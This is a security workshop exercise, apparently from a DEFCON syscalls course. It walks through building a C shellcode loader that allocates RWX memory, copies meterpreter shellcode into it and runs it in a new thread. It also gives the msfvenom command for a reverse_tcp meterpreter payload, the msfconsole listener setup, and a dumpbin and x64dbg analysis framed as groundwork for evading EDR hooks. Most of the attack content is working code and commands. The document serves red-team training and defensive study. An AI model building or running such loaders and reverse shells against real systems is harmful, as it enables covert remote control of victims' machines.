## Exercise: Win32-API Loader
In this exercise we will create our first shellcode loader based on **Win32 APIs** (high level APIs). This loader will be our reference for further development into a direct syscall and indirect syscall loader. 

![Prinicipal_Win32-apis](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/115bbe1f-506b-4e9e-b494-de65e7d850cf)

The **code template** for this tutorial can be found [**here**](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/tree/main/01-Chapter_1_POC/Win32API-Loader).
     
## Exercise tasks:
### Build Win32-API Loader
| Task Nr. | Task Description |
| :---:    | ---              |
| 1         | Download the Win32-API Loader POC for this chapter.                 |
| 2         | The code in the POC is partially complete. Following the instructions in this playbook, the student's task is to complete the code. They must use the code provided for the four Windows APIs and place them in the correct order in the code.                 |
| 3         | Then you have to create the meterpreter shellcode, paste it into the loader and compile the loader. |
| 4         | Create and run a staged x64 meterpreter listener using msfconsole.                 |
| 5         | Run your compiled .exe and check that a stable command and control channel opens.                  |

### Analyse Win32-API Loader
| Task Nr. | Task Description |
| :---:    | ---              |
| 6         | Use the Visual Studio **dumpbin** tool to analyse the Win32-API Loader. Are any Win32 APIs being imported from kernel32.dll? Is the result what you expected?                  |
| 7         | Use **x64dbg** to debug or analyse the Win32-API Loader. <ul><li>Check which Win32 APIs and native APIs are being imported. If they are being imported, from which module or memory location are they being imported? Is the result what you expected?</li><li>Check from which module or memory location the syscalls for the four APIs used are being executed. Is the result what you expected?</li><li>etc.</li></ul>                 |

## Visual Studio
The technical functionality of the Win32 API loader is relatively simple and therefore, in my opinion, perfect for rewriting the Win32 API loader step by step into a low level loader using direct or indirect system calls. The code for the Win32 API loader works like this.

### Thread Function
First, we need to define the thread function ``ExecuteShellcode`` which is later needed in the code for executing our shellcode. The ``ExecuteShellcode`` function acts as a thread function. A thread function is a function that is executed when a new thread is started. In Windows, when a new thread is created using ``CreateThread``, it expects a pointer to a function. This function, which we can refer to as the "thread function", is the starting address of the code that will be executed in the new thread.
<details>
    
```C
// Define the thread function for executing shellcode
// This function will be executed in a separate thread created later in the main function
DWORD WINAPI ExecuteShellcode(LPVOID lpParam) {
    // Create a function pointer called 'shellcode' and initialize it with the address of the shellcode
    void (*shellcode)() = (void (*)())lpParam;

    // Call the shellcode function using the function pointer
    shellcode();

    // Return 0 as the thread exit code
    return 0;
}
```
 </details> 
 
### Shellcode 
Within the main function, the variable ``code`` is defined, which is responsible for storing the meterpreter shellcode. The content of ``code`` is stored in the ``.text`` (code) section of the PE structure or, if the shellcode is larger than ``255 bytes``, the shellcode is stored in the ``.rdata`` section.
<details>
    
```C
// Insert the Meterpreter shellcode as an array of unsigned chars (replace the placeholder with actual shellcode)
    unsigned char code[] = "\xfc\x48\x83...";
```
</details>


### VirtualAlloc    
The ``VirtualAlloc`` Win32 API is used to reserve, commit, or change the state of a region of pages in the virtual address space of the calling process. This code block defines the function pointer ``void``, which points to the variable ``exec`` and stores the ``return`` address of the allocated memory using the Windows API ``VirtualAlloc``. For more details about the API or arguments, parameters, etc., see the official [Microsoft documentation](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc).
<details>
    
```C
// Allocate Virtual Memory with PAGE_EXECUTE_READWRITE permissions to store the shellcode
    // 'exec' will hold the base address of the allocated memory region
    void* exec = VirtualAlloc(0, sizeof(code), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
```
 </details>   


### WriteProcessMemory
The ``WriteProcessMemory`` function provided by the Windows API writes data to an area of memory in a specified process. The entire area to be written must be accessible (allocated memory, which in our case was previously done by using ``VirtualAlloc``), and attempts to write to inaccessible memory will result in an error. Using ``WriteProcessMemory`` copies the meterpreter shellcode into the allocated or committed memory. For more details about the API or arguments, parameters, etc., see the official [Microsoft documentation](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory).
<details>

```C
// Copy the shellcode into the allocated memory region using WriteProcessMemory
    SIZE_T bytesWritten;
    WriteProcessMemory(GetCurrentProcess(), exec, code, sizeof(code), &bytesWritten);
```
</details>
    

### CreateThread
The Win32 ``CreateThread`` API allows you to create a new thread of execution within your process. In our case, we are using this API to run our shellcode in a new thread rather than in the main thread. For more details about the API or arguments, parameters, etc., see the official [Microsoft documentation](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread).<p align="center">
<details>
    
```C
    // Create a new thread to execute the shellcode
    // Pass the address of the ExecuteShellcode function as the thread function, and 'exec' as its parameter
    // The returned handle of the created thread is stored in hThread
    HANDLE hThread = CreateThread(NULL, 0, ExecuteShellcode, exec, 0, NULL); 
```
</details>

### WaitForSingleObject    
And by using the Windows API ``WaitForSingleObject``, we ensure that the shellcode thread completes its execution before the main thread exits. With ``WaitForSingleObject``, the shellcode would still be executed correctly, but when the main thread exits and returns from main(), the process itself may exit, killing all threads that are still running. This includes the shellcode thread, which would be abruptly terminated even if it had not finished executing. This is why ``WaitForSingleObject`` is important and necessary. For more details about the API or arguments, parameters, etc., see the official [Microsoft documentation](https://learn.microsoft.com/en-us/windows/win32/api/synchapi/nf-synchapi-waitforsingleobject)

<details>  
    
```C
// Wait for the shellcode execution thread to finish executing
    // This ensures the main thread doesn't exit before the shellcode has finished running
    WaitForSingleObject(hThread, INFINITE);    
```
</details>    

#### `Task`    
Your task now is to complete the Win32 API loader POC by using the following code for the required Windows APIs. Remember that a correct order is required, allocate memory, copy shellcode into memory, execute in a new thread, and wait to exit the main thread until the new thread has been created.
<details>
    <summary>Code </summary>
    
```C
// Create a new thread to execute the shellcode
    // Pass the address of the ExecuteShellcode function as the thread function, and 'exec' as its parameter
    // The returned handle of the created thread is stored in hThread
    HANDLE hThread = CreateThread(NULL, 0, ExecuteShellcode, exec, 0, NULL);

    // Copy the shellcode into the allocated memory region using WriteProcessMemory
    SIZE_T bytesWritten;
    WriteProcessMemory(GetCurrentProcess(), exec, code, sizeof(code), &bytesWritten);

    // Allocate Virtual Memory with PAGE_EXECUTE_READWRITE permissions to store the shellcode
    // 'exec' will hold the base address of the allocated memory region
    void* exec = VirtualAlloc(0, sizeof(code), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
   
    // Wait for the shellcode execution thread to finish executing
    // This ensures the main thread doesn't exit before the shellcode has finished running
    WaitForSingleObject(hThread, INFINITE);
```
</details>

    
## Meterpreter Shellcode
#### `Task`
In this step, we will create our meterpreter shellcode for the Win32-API Loader with msfvenom in Kali Linux. To do this, we will use the following command and create x64 staged meterpreter shellcode.
<details>
    
**kali>**       
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IPv4_Redirector_or_IPv4_Kali LPORT=80 -f c > /tmp/shellcode.txt
```
<p align="center">
<img width="696" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/1867f9bb-96d5-4335-b7de-8c4ebd97d7a2">
</p>
    
The shellcode can then be copied into the Win32-API Loader POC by replacing the placeholder at the unsigned char, and the POC can be compiled as an x64 release.
<p align="center">
<img width="479" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/dc893b2f-b919-4a82-a2e7-3b0d5b4f9b1f">
</p>
</details>
    

## MSF-Listener
#### `Task`
Before we test the functionality of our Win32-API Loader, we need to create a listener within msfconsole.
<details>
    
**kali>**
```
msfconsole
```
**msf>**
```
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set lhost IPv4_Redirector_or_IPv4_Kali
set lport 80 
set exitonsession false
run
```
<p align="center">
<img width="510" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/1df9fae7-a73c-4825-8c32-c52229d4758b">
</p>
</details>
 
    
Once the listener has been successfully started, you can run your compiled Win32-API Loader. If all goes well, you should see an incoming command and control session.  
<details>
    
<p align="center">
<img width="674" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/5bbfc4a2-bbc5-4f8d-8350-51b9febc5c21">
</p>
</details>

## Loader Analysis: dumpbin
#### `Task`
The Visual Studio tool dumpbin can be used to check which Windows APIs are imported via ``kernel32.dll``. The following command can be used to check the imports. Which results do you expect?
<details>
    
**cmd>**  
```
cd C:\Program Files (x86)\Microsoft Visual Studio\2019\Community
dumpbin /imports Win32-API.exe
```
</details>
    
<details>
    <summary>Results</summary>   
In the case of the Win32-API Loader, you should see that the Windows APIs VirtualAlloc, WriteProcessMemory, CreateThread and WaitForSingleObject are correctly imported into the Win32-API Loader from the kernel32.dll.
<p align="center">
<img width="693" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/b14596b1-01b9-4c6d-9a13-7188aab8e42a">
</p>
</details>

    
## Loader Analysis: x64dbg
#### `Task`
The first step is to run your Win32-API Loader, check that the .exe is running and that a stable meterpreter C2 channel is open. 
Then we open x64dbg and attach to the running process, note that if you open the Win32-API Loader directly in x64dbg you need to run the assembly first.
     
<details>
<p align="center">
<img width="800" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/d7b8f8ae-370c-4dde-8e7a-4631e0e926ea">
</p>
<p align="center">
<img width="800" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/ae899e26-8595-4519-8532-bd7f688e2fbe">
</p>            
</details>    

#### `Task`
Then we want to check which APIs (Win32 or Native) or if the correct APIs are being imported and from which module or memory location. 
Remember that no direct syscalls or similar are used in the Win32-API Loader. What results do you expect?
     
<details>
    <summary>Results</summary>
     
Checking the imported symbols in our Win32-API Loader, we should see that the Win32 APIs ``VirtualAlloc``, ``WriteProcessMemory``, ``CreateThread`` and ``WaitForSingleObject`` are imported from ``kernel32.dll``. So the result is the same as with dumpbin and seems to be valid.  
     
![09](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/ac029189-6f5b-4f5d-b59e-0bb302220dd5)
     
   
</details>     

#### `Task`
We also want to check from which module or memory location the ``syscall stub`` of the native functions used is implemented, and also check from which module or memory location the ``syscall`` statement and ``return`` statement are executed.
     
<details>
    <summary>Results</summary>

We use the "Follow imported address" function in the Symbols tab by right-clicking on one of the four Win32 APIs used, e.g. ``VirtualAlloc``, and we can see that we jump to the location of ``kernel32.dll``.
     
![10](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/24a6192d-c626-4c9e-b3c8-fdd9583ab4d1)
     
In the next step we use the function "Follow in Dissassembler" to follow the memory address that jumps to the memory of the ``kernelbase.dll``.  
     
![11](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/e4b391e2-71c9-4be2-b3f2-33150f15d6be) 
     
![12](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/05821275-c5b3-4d3b-b30d-551dd8426fe6)
     
Then we use the Follow in dissassembler function again and follow the address that calls the native function ``Nt*`` or ``ZwAllocateVirtualMemory`` from a memory location in ``ntdll.dll``.      
     
![13](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/cc4f0fd9-28fc-4ad4-b2b7-cbe7d0a9501b)     
     
![14](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/c62241c6-e87f-413d-bbb6-10336b190211)
     
As expected, we go the normal way via ``malware.exe`` -> ``kernel32.dll`` -> ``kernelbase.dll`` -> ``ntdll.dll`` -> ``syscall``. The following illustration shows, that the ``syscall`` instruction and the ``return`` instruction are executed from a memory region in ``ntdll.dll`` as expected. 
     
![15](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/fbd31d8b-975b-421c-a597-5698e2c2a55e)    
</details>     


#### `Task`
At the very least, we want to identify the meterpreter shellcode in the ``.text`` section of the shellcode loader. To do this, have a look at the dissassembled code of Win32API-Loader.exe.
     
<details>
    <summary>Results</summary>
     
By using the "Follow in Disassembler" on the loader module, we can jump to the disassembled code from the shellcode loader. In my case, at the very top we can identify the meterpreter shellcode. As long as your shellcode size is less than or equal to ``255 bytes``, you will find the shellcode in the ``.text`` section of the shellcode loader. If the shellcode size is greater than ``255 bytes``, the shellcode will be stored in the ``.rdata`` section of the loader.
     
![image](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/0b5477bc-0b33-429b-90d2-718a84331128)
</details> 

   
## Summary: Win32-API Loader
- Syscall execution via normal transition from ``Win32-API Loader.exe`` -> ``kernel32.dll`` -> ``kernelbase.dll`` -> ``ntdll.dll`` -> ``syscall``
- Win32-API Loader imports Windows APIs from ``kernel32.dll``...
- ...then accesses or imports the native functions from ``ntdll.dll``...
- ...and finally executes the code of the corresponding native function, including the syscall instruction.  
- If an EDR uses user mode hooking in ``kernel32.dll`` or ``ntdll.dll``, the contents of ``malware.exe`` are redirected to the EDR's ``hooking.dll``.

